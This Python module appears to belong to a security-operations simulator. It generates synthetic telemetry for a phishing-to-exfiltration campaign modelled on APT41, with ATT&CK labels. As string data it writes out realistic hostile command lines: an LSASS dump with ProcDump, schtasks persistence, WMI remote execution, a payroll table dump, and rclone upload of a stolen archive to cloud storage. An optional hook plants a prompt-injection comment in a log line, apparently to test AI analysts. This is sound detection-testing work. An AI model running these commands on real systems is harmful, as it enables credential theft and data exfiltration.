"""Second ATT&CK campaign (CAMP-2): spearphishing, C2 over a web service, upload to cloud storage.

It follows the APT41 operation that used Google Command and Control (GC2), reported by Google in
2023, with post-exploitation steps common in ransomware intrusions:

1. a spearphishing link in an email opens Microsoft Edge from Outlook and downloads a ZIP file
   from Google Drive (T1566.002);
2. the user opens a shortcut in the ZIP that looks like a PDF. It shows a decoy invoice and
   starts an implant named like a OneDrive updater (T1204.002), which registers itself as a
   scheduled task (T1053.005);
3. the implant reads its commands from a Google Sheet (T1102.002), so its C2 traffic goes to
   Google addresses, which the policy gate never blocks;
4. discovery through the implant: privileged groups, domain trusts and a sweep of the network
   (T1087.002, T1482, T1018);
5. ProcDump dumps LSASS, which yields an IT administrator's privileged account (T1003.001);
6. lateral movement with WMI to a file server and a database server (T1047), after copying the
   tools over SMB (T1570);
7. collection of share contents and database rows, archived with WinRAR (T1039, T1213,
   T1560.001);
8. exfiltration of the archive with rclone to Google Drive (T1567.002).

There is no password spray and no VPN sign-in, so the sign-in stream sees nothing before
lateral movement. The attacker reacts to containment differently from the first campaign:
revoking or disabling the victim's account does not stop an implant that is already running,
while isolating the workstation does. Disabling the administrator stops lateral movement and
collection, and isolating the file server stops collection and the upload.
"""

from __future__ import annotations

import itertools
from datetime import datetime, timedelta
from typing import Any

from agentic_soc.simulator.campaign import INJECTION_COMMENT, Campaign
from agentic_soc.simulator.config import CampaignConfig
from agentic_soc.simulator.enterprise import Host, User
from agentic_soc.simulator.generators import BenignActivity
from agentic_soc.simulator.model import SimEvent
from agentic_soc.simulator.rng import rng_for

IMPLANT = "OneDriveStandaloneUpdater.exe"
LURE = "Invoice_Q3_2026"
EDGE = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"
PROCDUMP = r"C:\Users\Public\Music\procdump64.exe"
RAR = r"C:\ProgramData\WinRAR\rar.exe"
RCLONE = r"C:\ProgramData\rclone\rclone.exe"


class PhishingCampaign(Campaign):
    """The second campaign; :meth:`step` and the containment helpers come from :class:`Campaign`."""

    C2_TECHNIQUE = "T1102.002"

    def __init__(self, activity: BenignActivity, cfg: CampaignConfig | None = None) -> None:
        ctx = activity.ctx
        self.ctx = ctx
        self.cfg = cfg or ctx.config.campaign
        self.ent = ctx.ent
        self.control = ctx.control
        self.si, self.fl, self.pr = activity.signin, activity.flow, activity.process
        self.id = self.cfg.campaign_id
        self.rng = rng_for(ctx.seed, "campaign", self.id)
        rng = self.rng
        offset = self.cfg.start_offset_h + float(rng.uniform(-1, 1)) * self.cfg.start_jitter_h
        self.start = ctx.config.start + timedelta(hours=max(0.0, offset))
        self.domain = self.ent.config.org.domain

        infra = rng_for(ctx.seed, "campaign-infra", self.id)
        alloc, c2_blocks = self.ent.allocator, self.cfg.c2_blocks
        storage = self.cfg.exfil_blocks or c2_blocks
        self.c2_ips = [alloc.take(infra, c2_blocks[i % len(c2_blocks)])[0] for i in range(3)]
        self.exfil_ips = [alloc.take(infra, storage[i % len(storage)])[0] for i in range(3)]
        self.c2_index = 0
        self.c2_alive = True
        self.c2_port = int(rng.choice(self.cfg.c2_ports))
        self.beacon_period = float(rng.uniform(*self.cfg.beacon_period_s))
        self.beacon_jitter = float(rng.uniform(*self.cfg.beacon_jitter))
        self.exfil_target = float(rng.uniform(*self.cfg.exfil_gb)) * 1e9
        # The email goes to regular staff; the first one at work who opens it becomes the victim.
        staff = [u for u in self.ent.users if not u.is_admin]
        self.recipients: list[User] = [staff[int(i)] for i in rng.permutation(len(staff))]

        self.spray_ips: list[str] = []
        self.access_ips: list[str] = []
        self.compromised: dict[str, datetime] = {}
        self.burned: set[str] = set()
        self.burned_by: dict[str, str] = {}
        self.victim: User | None = None
        self.ws: Host | None = None
        self.access_ip: str | None = None
        self.session_start: datetime | None = None
        self.admin: str | None = None
        self.staging: Host | None = None
        self.db: Host | None = None
        self.compromised_hosts: set[str] = set()
        self.implants: dict[str, datetime] = {}
        self.streak: dict[str, int] = {}
        self.archive: str | None = None
        self.exfil_sent = 0.0
        self.exfil_blocked = 0.0
        self.status = "pending" if self.cfg.enabled else "disabled"
        self.stall_reason: str | None = None
        self.stopped_by: list[str] = []
        self.stage_times: dict[str, datetime] = {}
        self.pivots: list[dict[str, str]] = []
        self.used_ips: set[str] = set()
        self.n_events = 0
        self._agenda = []
        self._seq = itertools.count()
        if self.cfg.enabled:
            self._schedule(self.start, "phish", tries=0)

    # ------------------------------------------------------------------ helpers
    def _can_operate_ws(self, t: datetime) -> bool:
        # The attacker works only through the implant: no session to lose, nothing to sign in to.
        return self._implant_alive(self.ws, t)

    def _lost_control(self, t: datetime, stage: str) -> list[SimEvent]:
        if self.ws is not None and self._isolated(self.ws, t):
            return self._stall(
                t, f"foothold {self.ws.host_id} isolated before {stage}", ("isolate_host",)
            )
        if not self.c2_alive:
            return self._stall(t, f"C2 infrastructure blocked before {stage}", ("block_ip",))
        return self._stall(t, f"implant lost before {stage}")

    def _recipient_at(self, t: datetime) -> User | None:
        """The first recipient at work (not at lunch) when the email arrives, preferably in the
        office; workstations already isolated cannot open it."""
        day = self.ent.day_index(t)
        office: list[User] = []
        remote: list[User] = []
        for user in self.recipients:
            plan = self.ctx.planner.plan(user, day)
            if not plan.active(t) or plan.in_lunch(t):
                continue
            if self._isolated(self.ent.hosts_by_id[user.workstation], t):
                continue
            (remote if plan.remote else office).append(user)
        candidates = office or remote
        return candidates[0] if candidates else None

    def _wmi(self, t: datetime, host: Host, command: str) -> SimEvent:
        """The shell WMI starts for each remote command, with output redirected to ADMIN$."""
        redirect = f"1> \\\\127.0.0.1\\ADMIN$\\__{t.timestamp():.5f} 2>&1"
        return self.pr.make(t, host, "WmiPrvSE.exe", "cmd.exe", self.admin, self.rng,
                            command_line=f"cmd.exe /Q /c {command} {redirect}",
                            image_path="C:\\Windows\\System32\\cmd.exe", integrity="high",
                            label=self._label("lateral_movement", "T1047"))  # fmt: skip

    # ------------------------------------------------------------------ 1. initial access
    def _task_phish(self, t: datetime, tries: int) -> list[SimEvent]:
        if self.status == "pending":
            self.status = "active"
        if self.status != "active":
            return []
        victim = self._recipient_at(t)
        if victim is None:
            if tries >= 48:
                return self._stall(t, "nobody opened the phishing email")
            self._schedule(t + timedelta(hours=1), "phish", tries=tries + 1)
            return []
        ws = self.ent.hosts_by_id[victim.workstation]
        self.victim, self.ws = victim, ws
        self.compromised[victim.user_id] = t
        self.compromised_hosts.add(ws.host_id)
        self._mark("initial_access", t)
        label = self._label("initial_access", "T1566.002")
        url = f"https://drive.google.com/uc?export=download&id={self._rand_name(33)}"
        drive = self.exfil_ips[0]
        self.used_ips.add(drive)
        events = [
            self.pr.make(t, ws, "outlook.exe", "msedge.exe", victim.user_id, self.rng,
                         command_line=f'"{EDGE}" --single-argument {url}', image_path=EDGE, label=label),
            self.fl.make(t + self._secs(2, 6), self._host_ip(ws, t), drive, 443, self._u(3e3, 9e3),
                         self._u(1.5e6, 4e6), self._u(800, 3000), self.rng, label=label),
        ]  # fmt: skip
        self._schedule(t + self._gap(1, 4), "lure")
        return events

    # ------------------------------------------------------------------ 2. execution and C2
    def _task_lure(self, t: datetime) -> list[SimEvent]:
        if self.status != "active" or self.ws is None or self.victim is None:
            return []
        ws, account = self.ws, self.victim.user_id
        if self._isolated(ws, t):
            return self._stall(
                t, f"foothold {ws.host_id} isolated before execution", ("isolate_host",)
            )
        self._mark("execution", t)
        folder = f"C:\\Users\\{account}\\AppData\\Local\\Temp\\Temp1_{LURE}.zip\\{LURE}"
        dropped = f"{folder}\\.data\\{IMPLANT}"
        shortcut = f'cmd.exe /c start "" "{folder}\\{LURE}.pdf" & start "" /b "{dropped}"'
        if self.cfg.prompt_injection:
            shortcut += INJECTION_COMMENT
        installed = f"C:\\Users\\{account}\\AppData\\Local\\Microsoft\\OneDrive\\Update\\{IMPLANT}"
        task = f"OneDrive Standalone Update Task-S-1-5-21-{int(self.rng.integers(10**9, 10**10))}"
        execution = self._label("execution", "T1204.002")
        c2 = self.c2_ips[self.c2_index]
        events = [
            self.pr.make(t, ws, "explorer.exe", "cmd.exe", account, self.rng, command_line=shortcut,
                         image_path="C:\\Windows\\System32\\cmd.exe", label=execution),
            self.pr.make(t + timedelta(seconds=1), ws, "cmd.exe", IMPLANT, account, self.rng,
                         command_line=f'"{dropped}"', image_path=dropped, label=execution),
            self.fl.make(t + self._secs(5, 15), self._host_ip(ws, t), c2, self.c2_port, self._u(1500, 4000),
                         self._u(2e3, 2e4), self._u(300, 1200), self.rng,
                         label=self._label("command_and_control", self.C2_TECHNIQUE)),
            self.pr.make(t + self._secs(20, 90), ws, IMPLANT, "schtasks.exe", account, self.rng,
                         command_line=f'schtasks.exe /create /f /sc minute /mo 30 /tn "{task}" /tr "{installed}"',
                         image_path="C:\\Windows\\System32\\schtasks.exe",
                         label=self._label("execution", "T1053.005")),
        ]  # fmt: skip
        if self.control.is_blocked(c2, t):
            self._note_block(c2, t, threshold=1)
            if not self.c2_alive:
                return events + self._stall(
                    t, "C2 infrastructure blocked before command and control", ("block_ip",)
                )
        self.implants[ws.host_id] = t
        self._mark("command_and_control", t + timedelta(seconds=5))
        self._schedule(t + self._beacon_interval(), "beacon", host_id=ws.host_id)
        self._schedule(t + self._gap(15, 45), "discovery")
        return events

    # ------------------------------------------------------------------ 3. discovery
    def _task_discovery(self, t: datetime) -> list[SimEvent]:
        if self.status != "active":
            return []
        if not self._can_operate_ws(t) or self.ws is None or self.victim is None:
            return self._lost_control(t, "discovery")
        self._mark("discovery", t)
        ws, account = self.ws, self.victim.user_id
        accounts = self._label("discovery", "T1087.002")
        trusts = self._label("discovery", "T1482")
        systems = self._label("discovery", "T1018")
        commands = [
            (IMPLANT, "cmd.exe", "cmd.exe /c whoami /all & net group \"Domain Admins\" /domain"
             " & nltest /domain_trusts /all_trusts & net view /domain", accounts),
            ("cmd.exe", "whoami.exe", "whoami /all", accounts),
            ("cmd.exe", "net.exe", 'net group "Domain Admins" /domain', accounts),
            ("cmd.exe", "nltest.exe", "nltest /domain_trusts /all_trusts", trusts),
            ("cmd.exe", "net.exe", "net view /domain", systems),
        ]  # fmt: skip
        events: list[SimEvent] = []
        tt = t
        for parent, child, command, label in commands:
            events.append(self.pr.make(tt, ws, parent, child, account, self.rng,
                                       command_line=command, label=label))  # fmt: skip
            tt += self._secs(1, 6)
        ws_ip = self._host_ip(ws, t)
        for dc in self.ent.servers_by_role.get("dc", [])[:2]:
            events.append(self.fl.make(tt, ws_ip, dc.static_ip or "", 389, self._u(2e3, 6e3),
                                       self._u(2e4, 9e4), self._u(50, 400), self.rng, label=accounts))  # fmt: skip
        candidates = [h for h in self.ent.hosts if h.host_id != ws.host_id]
        n = min(int(self.rng.integers(*self.cfg.scan_targets)), len(candidates))
        for i in self.rng.choice(len(candidates), size=n, replace=False):
            host = candidates[int(i)]
            ip = host.static_ip or self.ctx.planner.workstation_ip(host.host_id, tt)
            if ip is None:
                continue
            port = 445 if self.rng.random() < 0.6 else 3389
            answered = self.rng.random() < 0.7
            events.append(self.fl.make(tt, ws_ip, ip, port, self._u(60, 180), self._u(60, 160) if answered else 0,
                                       self._u(1, 30) if answered else 0, self.rng, label=systems))  # fmt: skip
            tt += self._secs(0.5, 4)
        self._schedule(tt + self._gap(20, 50), "credential_access")
        return events

    # ------------------------------------------------------------------ 4. credential access
    def _task_credential_access(self, t: datetime) -> list[SimEvent]:
        if self.status != "active":
            return []
        if not self._can_operate_ws(t) or self.ws is None or self.victim is None:
            return self._lost_control(t, "credential_access")
        self._mark("credential_access", t)
        ws, account = self.ws, self.victim.user_id
        label = self._label("credential_access", "T1003.001")
        dump = f"C:\\Users\\Public\\Music\\{self._rand_name()}.dmp"
        command = f"{PROCDUMP} -accepteula -r -ma lsass.exe {dump}"
        events = [
            self.pr.make(t, ws, IMPLANT, "cmd.exe", account, self.rng, command_line=f"cmd.exe /c {command}",
                         image_path="C:\\Windows\\System32\\cmd.exe", integrity="high", label=label),
            self.pr.make(t + timedelta(seconds=1), ws, "cmd.exe", "procdump64.exe", account, self.rng,
                         command_line=command, image_path=PROCDUMP, integrity="high", label=label),
            self.fl.make(t + self._secs(60, 180), self._host_ip(ws, t), self.c2_ips[self.c2_index],
                         self.c2_port, self._u(5e6, 1.5e7), self._u(2e3, 8e3), self._u(4e3, 2e4),
                         self.rng, label=label),
        ]  # fmt: skip
        admins = [u for u in self.ent.admins if u.user_id != account and u.admin_account]
        if not admins:
            return events + self._stall(t, "credential dump yielded no privileged account")
        self.admin = admins[int(self.rng.integers(len(admins)))].admin_account
        self._schedule(t + self._gap(20, 60), "lateral_movement")
        return events

    # ------------------------------------------------------------------ 5. lateral movement
    def _task_lateral_movement(self, t: datetime) -> list[SimEvent]:
        if self.status != "active":
            return []
        if not self._can_operate_ws(t) or self.ws is None or self.admin is None:
            return self._lost_control(t, "lateral_movement")
        files = self.ent.servers_by_role.get("file", [])
        dbs = self.ent.servers_by_role.get("db", [])
        if not files:
            return self._stall(t, "no file server to stage data")
        if self.staging is None:
            self.staging = files[int(self.rng.integers(len(files)))]
            self.db = dbs[int(self.rng.integers(len(dbs)))] if dbs else None
        staging, ws_ip = self.staging, self._host_ip(self.ws, t)
        principal = self.si.principal(self.admin)
        wmi = self._label("lateral_movement", "T1047")
        if self.control.is_disabled(self.admin, t):
            failed = self.si.make(t, principal, ws_ip, staging.role, "network", "kerberos", "failure",
                                  source="dc", failure_reason="account_disabled",
                                  dst_host=staging.host_id, label=wmi)  # fmt: skip
            return [
                failed,
                *self._stall(
                    t, "privileged account disabled before lateral movement", ("disable_account",)
                ),
            ]
        self._mark("lateral_movement", t)
        events: list[SimEvent] = []
        tt = t
        for target in [h for h in (staging, self.db) if h is not None]:
            if self._isolated(target, tt):
                continue
            tip = target.static_ip or ""
            events += [
                self.si.make(tt, principal, ws_ip, target.role, "network", "kerberos", source="dc",
                             dst_host=target.host_id, label=wmi),
                self.fl.make(tt + timedelta(seconds=1), ws_ip, tip, 135, self._u(1500, 4000),
                             self._u(1500, 4000), self._u(20, 80), self.rng, label=wmi),
                self.fl.make(tt + timedelta(seconds=2), ws_ip, tip, int(self.rng.integers(49152, 65535)),
                             self._u(5e3, 2e4), self._u(3e3, 1e4), self._u(200, 900), self.rng, label=wmi),
                self._wmi(tt + timedelta(seconds=4), target, "whoami /all"),
            ]  # fmt: skip
            self.compromised_hosts.add(target.host_id)
            tt += self._gap(2, 6)
        if self._isolated(staging, tt):
            return events + self._stall(
                tt, "staging host isolated during lateral movement", ("isolate_host",)
            )
        # WinRAR and rclone for the staging host, copied over SMB.
        events.append(self.fl.make(tt, ws_ip, staging.static_ip or "", 445, self._u(2.2e7, 3e7),
                                   self._u(4e4, 1e5), self._u(800, 3000), self.rng,
                                   label=self._label("lateral_movement", "T1570")))  # fmt: skip
        self._schedule(tt + self._gap(15, 40), "collection")
        return events

    # ------------------------------------------------------------------ 6. collection
    def _task_collection(self, t: datetime) -> list[SimEvent]:
        if self.status != "active":
            return []
        staging, admin = self.staging, self.admin
        if staging is None or admin is None or self._isolated(staging, t):
            by = ("isolate_host",) if self._isolated(staging, t) else ()
            return self._stall(t, "staging host isolated before collection", by)
        if not self._can_operate_ws(t):
            return self._lost_control(t, "collection")
        if self.control.is_disabled(admin, t):
            failed = self.si.make(t, self.si.principal(admin), self._host_ip(self.ws, t), staging.role,  # type: ignore[arg-type]
                                  "network", "kerberos", "failure", source="dc",
                                  failure_reason="account_disabled", dst_host=staging.host_id,
                                  label=self._label("collection", "T1039"))  # fmt: skip
            return [
                failed,
                *self._stall(
                    t, "privileged account disabled before collection", ("disable_account",)
                ),
            ]
        self._mark("collection", t)
        st_ip = staging.static_ip or ""
        events: list[SimEvent] = []
        tt = t
        if self.db is not None and not self._isolated(self.db, tt):
            rows = self._u(3e8, 1.2e9)
            query = (f'sqlcmd.exe -S {self.db.fqdn} -E -Q "SELECT * FROM Payroll.dbo.Employees" '
                     '-o D:\\Temp\\p\\emp.csv -s ","')  # fmt: skip
            label = self._label("collection", "T1213")
            events += [
                self._wmi(tt, staging, query),
                self.pr.make(tt + timedelta(seconds=1), staging, "cmd.exe", "sqlcmd.exe", admin, self.rng,
                             command_line=query, integrity="high", label=label,
                             image_path="C:\\Program Files\\Microsoft SQL Server\\Client SDK\\ODBC\\170\\Tools\\Binn\\sqlcmd.exe"),
                self.fl.make(tt + timedelta(seconds=2), st_ip, self.db.static_ip or "", 1433, self._u(5e3, 2e4),
                             rows, rows / 8e6 * 1000, self.rng, label=label),
            ]  # fmt: skip
            tt += timedelta(seconds=rows / 8e6 + 30)
        label = self._label("collection", "T1039")
        for share in [h for h in self.ent.servers_by_role.get("file", []) if h is not staging][:2]:
            if self._isolated(share, tt):
                continue
            pulled = self._u(4e8, 1.5e9)
            command = f"robocopy.exe \\\\{share.fqdn}\\hr D:\\Temp\\p\\hr /E /R:0"
            events += [
                self._wmi(tt, staging, command),
                self.pr.make(tt + timedelta(seconds=1), staging, "cmd.exe", "robocopy.exe", admin, self.rng,
                             command_line=command, integrity="high", label=label),
                self.fl.make(tt + timedelta(seconds=2), st_ip, share.static_ip or "", 445, self._u(1e5, 5e5),
                             pulled, pulled / 1e8 * 1000, self.rng, label=label),
            ]  # fmt: skip
            tt += timedelta(seconds=pulled / 1e8 + 20)
        self.archive = f"C:\\ProgramData\\Microsoft\\Windows\\WER\\Temp\\{self._rand_name()}.rar"
        command = f"{RAR} a -hp{self._rand_name(10)} -m1 -r {self.archive} D:\\Temp\\p"
        events += [
            self._wmi(tt + timedelta(seconds=30), staging, command),
            self.pr.make(tt + timedelta(seconds=31), staging, "cmd.exe", "rar.exe", admin, self.rng,
                         command_line=command, image_path=RAR, integrity="high",
                         label=self._label("collection", "T1560.001")),
        ]  # fmt: skip
        self._schedule(tt + self._gap(20, 60), "exfiltration", first=True)
        return events

    # ------------------------------------------------------------------ 7. exfiltration
    def _task_exfiltration(self, t: datetime, first: bool = False) -> list[SimEvent]:
        if self.status != "active":
            return []
        staging = self.staging
        if staging is None:
            return self._stall(t, "no staging host before exfiltration")
        if self._isolated(staging, t):
            when = "during" if self.exfil_sent else "before"
            return self._stall(t, f"staging host isolated {when} exfiltration", ("isolate_host",))
        label = self._label("exfiltration", "T1567.002")
        events: list[SimEvent] = []
        if first:
            remote = f"gd{self._rand_name(4)}"
            command = (f'{RCLONE} copy "{self.archive}" {remote}:sync --config '
                       "C:\\ProgramData\\rclone\\rclone.conf --transfers 4 --tpslimit 4 -q")  # fmt: skip
            events += [
                self._wmi(t, staging, command),
                self.pr.make(t + timedelta(seconds=1), staging, "cmd.exe", "rclone.exe", self.admin, self.rng,
                             command_line=command, image_path=RCLONE, integrity="high", label=label),
            ]  # fmt: skip
            t += timedelta(seconds=2)
        # rclone uploads on its own once started: only isolating the file server stops it.
        live = [ip for ip in self.exfil_ips if not self.control.is_blocked(ip, t)]
        if not live:
            return events + self._stall(
                t, "cloud storage blocked during exfiltration", ("block_ip",)
            )
        destination = live[0]
        self.used_ips.add(destination)
        chunk = self._u(8e7, 2.5e8)
        events.append(self.fl.make(t, staging.static_ip or "", destination, 443, chunk, chunk * 0.003,
                                   chunk / 4e6 * 1000, self.rng, label=label))  # fmt: skip
        self._mark("exfiltration", t)
        self.exfil_sent += chunk
        if self.exfil_sent >= self.exfil_target:
            self.status = "completed"
            self.stage_times["exfil_complete"] = t
        else:
            self._schedule(t + self._gap(1, 4), "exfiltration")
        return events

    # ------------------------------------------------------------------ ground truth
    def truth(self) -> dict[str, Any]:
        return super().truth() | {
            "kind": "phishing",
            "exfil_ips": [ip for ip in self.exfil_ips if ip in self.used_ips],
        }
